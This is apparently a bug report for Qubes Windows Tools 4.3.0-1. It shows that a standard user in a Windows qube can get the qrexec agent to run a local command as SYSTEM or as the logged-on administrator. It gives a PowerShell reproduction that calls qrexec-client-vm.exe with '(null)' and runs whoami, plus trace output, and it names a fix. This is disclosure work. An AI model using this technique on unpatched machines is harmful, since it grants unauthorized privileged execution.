### Qubes OS release

R4.3 (Qubes Windows Tools 4.3.0-1)

### Brief summary

Qubes Windows Tools lets a standard user of a Windows qube run a command as SYSTEM or as the administrator who is logged on. For a qrexec call that the policy allows, the qrexec agent trusts the caller's choice of account for the local command. It isn't a security issue for Qubes OS, since the command still runs inside the same qube.

### Steps to reproduce

You need a Windows 11 qube with Qubes Windows Tools. The administrator is logged on, and the qube has a second local account that is a standard user. The policy must allow the qube to call a qrexec service in another qube.

1. In the administrator's PowerShell window, start the qrexec client as the standard user. `(null)` is literal and selects SYSTEM:

   ```powershell
   $pw = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
   $cred = New-Object System.Management.Automation.PSCredential("<STANDARD_USER>", $pw)
   $p = Start-Process -FilePath "C:\Program Files\Qubes Tools\bin\qrexec-client-vm.exe" -ArgumentList "<QUBE>|<SERVICE>|(null)|C:\Windows\System32\cmd.exe /c whoami > C:\Users\Public\who.txt" -Credential $cred -WorkingDirectory "C:\Users\Public" -PassThru -Wait -WindowStyle Hidden
   ```
2. After a few seconds, read `C:\Users\Public\who.txt`.
3. Repeat steps 1 and 2 with the administrator's name in place of `(null)` and `C:\Users\Public\who2.txt` as the file.

### Expected behavior

The agent runs the local command as the calling user or refuses the request.

### Actual behavior

The command ran as SYSTEM. With the administrator's name, it ran as the administrator. In the output of my run, `user` is the administrator and `testuser` is the standard user:

```text
-- caller: testuser (standard user, not logged on); requested handler user: '(null)'
[...]
   local handler ran as: nt authority\system
-- caller: testuser (standard user, not logged on); requested handler user: 'user'
[...]
   local handler ran as: host\user
```

### Additional information

QubesOS/qubes-core-agent-windows#19 fixes this and explains the cause. It needs QubesOS/qubes-windows-utils#11.

On a default install, the policy already allows one such call: `qubes.NotifyTools` to dom0 ([`90-default.policy`](https://github.com/QubesOS/qubes-core-admin/blob/16d5a7333423497c0dcfd4ced50a69e958b0743b/qubes-rpc-policy/90-default.policy#L28)). I didn't test with that service.

<details><summary>Trace: stock Qubes Windows Tools 4.3.0-1 in a Windows 11 qube, three requests by a standard user</summary>

Excerpt of the output linked below. I replaced the names of the other qube, the test service, the result files and the standard user with neutral ones. In the third request, the standard user asked for its own account, and no result file appeared within 25 seconds.

```text
-- caller: testuser (standard user, not logged on); requested handler user: '(null)'
   qrexec-client-vm.exe other-qube|test.Echo|(null)|C:\Windows\System32\cmd.exe /c whoami > C:\Users\Public\who-_null_.txt
   qrexec-client-vm exit code: 0
   local handler ran as: nt authority\system
-- caller: testuser (standard user, not logged on); requested handler user: 'user'
   qrexec-client-vm.exe other-qube|test.Echo|user|C:\Windows\System32\cmd.exe /c whoami > C:\Users\Public\who-user.txt
   qrexec-client-vm exit code: 0
   local handler ran as: host\user
-- caller: testuser (standard user, not logged on); requested handler user: 'TESTUSER'
   qrexec-client-vm.exe other-qube|test.Echo|TESTUSER|C:\Windows\System32\cmd.exe /c whoami > C:\Users\Public\who-TESTUSER.txt
   qrexec-client-vm exit code: 0
   local handler did not run (no C:\Users\Public\who-TESTUSER.txt after 25 s)
```

Full output: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/7a5375e4b11c37f921f87034962d67ce1eed2e94/proofs/QubesOS__qubes-core-agent-windows__19/runs/pr19-before-stock-c.txt

</details>

Models used: finding by unknown, verification by Claude Opus 5.5, review by Claude Opus 5.5, GPT 6.3 Astra, Gemini 4 Neon and Gemini 4 Carbon (earlier review: unknown), text by Claude Fable 5.2.

Written with AI assistance.
